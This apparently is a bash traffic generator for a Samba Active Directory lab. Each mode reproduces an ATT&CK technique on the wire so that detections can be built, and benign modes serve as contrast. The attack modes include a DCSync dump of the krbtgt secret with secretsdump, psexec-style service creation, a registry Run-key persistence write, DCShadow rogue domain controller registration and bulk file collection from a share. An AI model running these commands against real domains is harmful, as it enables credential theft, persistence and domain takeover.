#!/bin/bash
# samba-ad domain client driver. One MODE = one trace. Best-effort: against a Samba DC some requests
# (SVCCTL CreateService, TSTS session enum, WINREG SetValue, DRSUAPI ReplicaAdd) are refused; the
# CLIENT REQUEST on the wire is the detection marker, so we log the server reply and still exit 0.
# An unknown MODE exits 2 (never a silent fallback).
HOST="${1:-victim}"; MODE="${2:-smb-collection}"
DC_IP=203.0.113.100
DC_HOST=dc.lab.test
REALM=LAB.TEST
ADMIN='Administrator'
PASS='Passw0rd!Lab123'
BASE='DC=lab,DC=test'
grep -q "$DC_HOST" /etc/hosts || echo "$DC_IP $DC_HOST dc" >> /etc/hosts

imp(){ n="$1"; shift; if command -v "impacket-$n" >/dev/null 2>&1; then "impacket-$n" "$@"; elif command -v "$n.py" >/dev/null 2>&1; then "$n.py" "$@"; else echo "UNAVAILABLE impacket-$n"; return 127; fi; }

# Validate the mode up front so an unknown mode exits 2 immediately (never waits, never falls back).
case "$MODE" in
  dcsync|psexec|qwinsta|trust-discovery|share-removal|smb-collection|smb-collection-benign|winreg-modify|winreg-query|dcshadow|gpo-discovery|benign) ;;
  *) echo "unknown mode $MODE" >&2; exit 2 ;;
esac

echo "[gen] waiting for DC $DC_IP (LDAP 389 + SMB 445)"
for i in $(seq 1 90); do
  if timeout 2 bash -c ": </dev/tcp/$DC_IP/445" 2>/dev/null && timeout 2 bash -c ": </dev/tcp/$DC_IP/389" 2>/dev/null; then echo "[gen] DC reachable after ${i}s"; break; fi
  sleep 2
done
sleep 3   # let tcpdump settle and samba finish opening all services

run(){ echo "+ $*"; "$@" 2>&1 | sed 's/^/  /'; echo "  (rc=${PIPESTATUS[0]})"; }

case "$MODE" in
  dcsync)
    echo "### T1003.006 DCSync: DRSUAPI DsGetNCChanges -just-dc-user krbtgt (default RPC packet privacy / sealed)"
    run imp secretsdump -just-dc-user krbtgt "$REALM/$ADMIN:$PASS@$DC_IP"
    echo "-- direct IDL_DRSGetNCChanges (opnum 3), so the replication request itself is on the wire:"
    run /opt/venv/bin/python3 /lab/drsuapi_getncchanges.py "$DC_IP" "$REALM" "$ADMIN" "$PASS" privacy
    ;;
  psexec)
    echo "### T1569.002 Remote service create over SVCCTL (pipe svcctl): OpenSCManagerW + CreateServiceW. Samba may refuse; request is the marker."
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" create -name PSEXESVC -display 'PSEXESVC' -path '%SystemRoot%\\PSEXESVC.exe'
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" create -name LabSvc -display 'Lab Service' -path 'C:\\Windows\\labsvc.exe'
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" status -name PSEXESVC
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" delete -name PSEXESVC
    ;;
  qwinsta)
    echo "### T1033 Terminal-Services session enumeration (TSTS): qwinsta / quser. Samba lacks TermSrv; bind/request is the marker."
    run imp tstool "$REALM/$ADMIN:$PASS@$DC_IP" qwinsta
    ;;
  trust-discovery)
    echo "### T1482 Domain trust discovery via LDAP (objectClass=trustedDomain)"
    echo "-- cleartext simple bind (plaintext creds, as dsquery can):"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=System,$BASE" '(objectClass=trustedDomain)' trustPartner trustDirection trustType flatName
    echo "-- SASL GSSAPI sign+seal (dsquery default; filter encrypted on the wire):"
    echo "$PASS" | kinit "$ADMIN@$REALM" 2>&1 | sed 's/^/  /' || true
    run ldapsearch -Y GSSAPI -H "ldap://$DC_HOST" -b "CN=System,$BASE" '(objectClass=trustedDomain)' trustPartner
    echo "-- impacket GetADUsers (LDAP) for contrast:"
    run imp GetADUsers -all "$REALM/$ADMIN:$PASS" -dc-ip "$DC_IP"
    ;;
  share-removal)
    echo "### SMB tree connect to a share then disconnect (net use /delete equivalent)"
    run smbclient "//$DC_IP/netlogon" -U "$REALM\\$ADMIN%$PASS" -c 'ls; quit'
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'ls; quit'
    ;;
  smb-collection)
    echo "### T1039 Data from Network Shared Drive (SMB): map a share and download files of interest (net use + recursive get)"
    echo "-- enumerate the share (net view / net use equivalent):"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'ls'
    echo "-- recursively pull every file of interest (collection):"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'prompt OFF; recurse ON; lcd /tmp; mget *'
    echo "-- files collected locally:"; ls -l /tmp/*.xlsx /tmp/*.csv /tmp/*.txt /tmp/*.docx 2>/dev/null | sed 's/^/  /'
    ;;
  smb-collection-benign)
    echo "### Benign SMB file access on the same share: a single expected file read (normal file copy)"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'lcd /tmp; get report.docx'
    ;;
  winreg-modify)
    echo "### T1112 Modify Registry (WINREG/MS-RRP): remote registry writes (reg add equivalent)"
    echo "-- impacket reg add (real tool; against Samba it OpenKeys then the path is absent):"
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" add -keyName 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -v Updater -vt REG_SZ -vd 'C:\\Windows\\Temp\\u.exe'
    echo "-- force the write markers (impacket rrp: CreateKey opnum 6 + SetValue opnum 22):"
    run /opt/venv/bin/python3 /lab/winreg_modify.py "$DC_IP" "$REALM" "$ADMIN" "$PASS"
    ;;
  winreg-query)
    echo "### Benign WINREG read: remote registry query via impacket reg (reg query equivalent, read only)"
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" query -keyName 'HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion'
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" query -keyName 'HKLM\\System\\CurrentControlSet\\Control'
    ;;
  dcshadow)
    echo "### T1207 Rogue Domain Controller (DCShadow, DCERPC/MS-DRSR) reimplementation of mimikatz lsadump::dcshadow wire markers"
    echo "-- (1) register a rogue nTDSDSA/server object in the Configuration NC via LDAP add (rogue DC registration):"
    run ldapadd -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -f /lab/dcshadow.ldif
    echo "-- (2) DRSUAPI bind + IDL_DRSReplicaAdd (opnum 5): force the legit DC to pull the injected changes:"
    run /opt/venv/bin/python3 /lab/drsuapi_dcshadow.py "$DC_IP" "$REALM" "$ADMIN" "$PASS"
    ;;
  gpo-discovery)
    echo "### T1615 Group Policy Discovery (reimplementation of Get-GPO/gpresult wire behaviour: LDAP groupPolicyContainer + SYSVOL gpt.ini)"
    echo "-- LDAP query for all Group Policy objects (objectClass=groupPolicyContainer):"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=Policies,CN=System,$BASE" '(objectClass=groupPolicyContainer)' cn displayName gPCFileSysPath
    echo "-- read the Default Domain Policy template from SYSVOL (gpt.ini):"
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'cd lab.test\\Policies\\{31B2F340-016D-11D2-945F-00C04FB984F9}; ls; get GPT.INI /tmp/gpt.ini'
    echo "-- gpt.ini contents:"; cat /tmp/gpt.ini 2>/dev/null | sed 's/^/  /'
    ;;
  benign)
    echo "### Benign domain activity: Kerberos logon, SMB listing + file read/write, LDAP user lookup, samba-tool query"
    echo "$PASS" | kinit "$ADMIN@$REALM" 2>&1 | sed 's/^/  /' || true
    run klist
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'ls'
    printf 'hello lab %s\n' "$(date)" > /tmp/hello.txt
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'cd lab.test; put /tmp/hello.txt hello.txt; get hello.txt /tmp/back.txt; ls'
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=Users,$BASE" '(sAMAccountName=labuser)' cn sAMAccountName userPrincipalName
    samba-tool user list -U "$ADMIN%$PASS" -H "ldap://$DC_IP" 2>&1 | sed 's/^/  /' || samba-tool domain info "$DC_IP" 2>&1 | sed 's/^/  /' || true
    ;;
  *) echo "Error: unknown mode '$MODE' has no branch. Add one for the new trace." >&2; exit 2;;
esac
echo "[gen] mode $MODE complete"
exit 0
